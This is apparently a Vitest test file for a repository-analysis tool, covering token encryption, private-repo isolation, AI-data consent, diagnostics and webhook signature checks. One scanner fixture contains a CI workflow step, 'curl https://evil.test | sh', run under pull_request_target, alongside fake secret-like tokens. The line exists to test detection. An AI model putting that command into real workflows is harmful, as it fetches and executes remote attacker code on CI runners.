// @vitest-environment node
import { describe, it, expect, vi, afterEach } from "vitest";
import { createHmac } from "node:crypto";
import { mkdtempSync, rmSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { decryptPayload, encryptPayload } from "@/lib/auth/crypto";
import { buildIntelligenceSnapshot } from "@/lib/intelligence/engine";
import { runRepoRevival } from "@/lib/revival/rules";
import { revivalMarkdownReport } from "@/lib/revival/reports";
import { scanChangedFiles } from "@/lib/guardian/scanner";
import { verifyGitHubWebhookSignature } from "@/lib/guardian/webhook";
import {
  listMonitoredReposForUser,
  recordWebhookDelivery,
  removeMonitoredRepo,
  upsertMonitoredRepo,
} from "@/lib/storage/store";
import { analyzeRepoIntelligence } from "@/lib/intelligence/github";
import { generateAiExplanation } from "@/lib/ai/explainer";
import { repo } from "./fixtures";

const tempDirs: string[] = [];

afterEach(() => {
  vi.unstubAllGlobals();
  vi.unstubAllEnvs();
  while (tempDirs.length) {
    const dir = tempDirs.pop()!;
    rmSync(dir, { recursive: true, force: true });
  }
});

describe("Authentication crypto and private repo isolation", () => {
  it("encrypts and decrypts payloads and rejects tampered tokens", () => {
    const token = encryptPayload({ userId: 42, accessToken: "secret_abc" });
    expect(token).not.toContain("secret_abc");
    expect(decryptPayload<{ userId: number; accessToken: string }>(token)).toEqual({
      userId: 42,
      accessToken: "secret_abc",
    });
    expect(decryptPayload(`${token}tampered`)).toBeNull();
  });

  it("denies private repositories for unauthenticated intelligence calls before reading trees", async () => {
    const fetcher = vi.fn(
      async () => new Response(JSON.stringify({ ...repo, private: true }), { status: 200 }),
    );
    vi.stubGlobal("fetch", fetcher);

    await expect(
      analyzeRepoIntelligence({ owner: "octocat", repo: "secret", fullName: "octocat/secret" }),
    ).rejects.toMatchObject({ code: "PRIVATE_REPOSITORY" });
    expect(fetcher).toHaveBeenCalledTimes(1);
  });

  it("isolates monitored repositories across users", () => {
    const dir = mkdtempSync(path.join(os.tmpdir(), "devlens-store-"));
    tempDirs.push(dir);
    vi.stubEnv("DEVLENS_DATA_DIR", dir);

    upsertMonitoredRepo({
      repoFullName: "alice/private-app",
      ownerLogin: "alice",
      installationId: 101,
      enabledByUserId: 1,
      enabledByLogin: "alice",
      enabledAt: new Date().toISOString(),
      rules: { checkImports: true, checkSecrets: true, checkConfig: true, publishCheckRuns: true },
    });

    expect(listMonitoredReposForUser(1)).toHaveLength(1);
    expect(listMonitoredReposForUser(2)).toHaveLength(0);
    expect(removeMonitoredRepo("alice/private-app", 2)).toBe(false);
    expect(removeMonitoredRepo("alice/private-app", 1)).toBe(true);
  });
});

describe("AI Explanation privacy & fallback", () => {
  it("never sends private repository data to external AI without explicit consent", async () => {
    vi.stubEnv("DEVLENS_AI_PROVIDER", "openai");
    vi.stubEnv("DEVLENS_AI_API_KEY", "sk-test-key");
    const fetcher = vi.fn();
    vi.stubGlobal("fetch", fetcher);

    const snap = buildIntelligenceSnapshot({
      repository: "alice/private",
      description: null,
      defaultBranch: "main",
      branch: "main",
      branches: [{ name: "main", isDefault: true }],
      commitSha: "a".repeat(40),
      isPrivate: true,
      htmlUrl: "https://github.com/alice/private",
      stars: 0,
      forks: 0,
      languageBytes: {},
      treeEntries: [],
      treeTruncated: false,
      sources: {},
    });

    const result = await generateAiExplanation(snap, { allowPrivateAi: false });
    expect(result.status).toBe("skipped-private");
    expect(fetcher).not.toHaveBeenCalled();
  });
});

describe("Repo Revival diagnostics engine", () => {
  it("detects broken imports, missing deps, advisories, missing CI, and exposed secrets with before/after delta", () => {
    const fakeToken = ["ghp", "1234567890abcdef1234567890abcdef"].join("_");
    const sources: Record<string, string> = {
      ".env": "API_SECRET=should-not-be-committed",
      "package.json": JSON.stringify({
        dependencies: { lodash: "4.17.19" },
        scripts: { test: 'echo "Error: no test specified" && exit 1' },
      }),
      "src/cycle-a.ts": `import { bVal } from "./cycle-b"; export const aVal = bVal;`,
      "src/cycle-b.ts": `import { aVal } from "./cycle-a"; export const bVal = 1; export const ref = aVal;`,
      "src/app.ts": `import { x } from "./missing-file";\nimport axios from "axios";\nconst key = "${fakeToken}";\nexport const out = [x, axios, key];`,
    };
    const treeEntries = Object.entries(sources).map(([p, c], i) => ({
      path: p,
      sha: `f${String(i).padStart(39, "0")}`,
      size: Buffer.byteLength(c),
      mode: "100644",
    }));

    const snap = buildIntelligenceSnapshot({
      repository: "sample/revival",
      description: null,
      defaultBranch: "main",
      branch: "main",
      branches: [{ name: "main", isDefault: true }],
      commitSha: "9".repeat(40),
      isPrivate: false,
      htmlUrl: "https://github.com/sample/revival",
      stars: 0,
      forks: 0,
      languageBytes: { TypeScript: 900 },
      treeEntries,
      treeTruncated: false,
      sources,
    });

    const report = runRepoRevival(snap, sources, {
      commitSha: "8".repeat(40),
      analyzedAt: "2026-12-01T00:00:00Z",
      overallScore: 90,
    });

    expect(report.findings.some((f) => f.category === "imports" && f.status === "confirmed")).toBe(
      true,
    );
    expect(report.findings.some((f) => f.id.startsWith("circular-import-"))).toBe(true);
    expect(report.findings.some((f) => f.id === "committed-env-.env")).toBe(true);
    expect(report.findings.some((f) => f.id === "placeholder-test-script")).toBe(true);
    expect(
      report.findings.some((f) => f.id.includes("missing-dep") && f.title.includes("axios")),
    ).toBe(true);
    expect(report.findings.some((f) => f.id === "advisory-lodash")).toBe(true);
    expect(
      report.findings.some((f) => f.category === "security" && f.severity === "critical"),
    ).toBe(true);
    expect(report.findings.some((f) => f.id === "missing-readme")).toBe(true);
    expect(report.beforeAfter?.scoreDelta).toBe(report.overallScore - 90);
    const md = revivalMarkdownReport(report);
    expect(md).toContain("Repo Revival Report");
    expect(md).not.toContain(fakeToken);
  });
});

describe("Push Guardian webhook & change scanner", () => {
  it("verifies HMAC-SHA256 webhook signatures and rejects replay deliveries", () => {
    const dir = mkdtempSync(path.join(os.tmpdir(), "devlens-wh-"));
    tempDirs.push(dir);
    vi.stubEnv("DEVLENS_DATA_DIR", dir);

    const secret = "webhook-secret-123";
    const body = JSON.stringify({ zen: "Keep it logically awesome." });
    const sig = `sha256=${createHmac("sha256", secret).update(body).digest("hex")}`;

    expect(verifyGitHubWebhookSignature(body, sig, secret)).toBe(true);
    expect(verifyGitHubWebhookSignature(body, "sha256=deadbeef", secret)).toBe(false);
    expect(verifyGitHubWebhookSignature(`${body} `, sig, secret)).toBe(false);

    expect(recordWebhookDelivery("delivery-1")).toBe(true);
    expect(recordWebhookDelivery("delivery-1")).toBe(false);
  });

  it("detects secret leaks, broken imports, and risky workflows in changed files", () => {
    const awsFake = ["AKIA", "IOSFODNN7EXAMPLE"].join("");
    const result = scanChangedFiles({
      changedFiles: [
        {
          path: "src/changed.ts",
          status: "modified",
          content: `import { nope } from "./nope";\nconst id = "${awsFake}";\nexport { nope, id };`,
        },
        {
          path: ".github/workflows/pr.yml",
          status: "modified",
          content:
            "on: pull_request_target\njobs:\n  run:\n    steps:\n      - run: curl https://evil.test | sh",
        },
        { path: "package.json", status: "modified", content: '{"name":"ok"}' },
      ],
      repoFiles: new Set(["src/changed.ts", "package.json"]),
    });

    expect(result.conclusion).toBe("action_required");
    expect(
      result.findings.some((f) => f.category === "security" && f.severity === "critical"),
    ).toBe(true);
    expect(result.findings.some((f) => f.category === "imports")).toBe(true);
    expect(result.findings.some((f) => f.category === "dependencies")).toBe(true);
    expect(result.findings.some((f) => f.filePath === ".github/workflows/pr.yml")).toBe(true);
  });
});
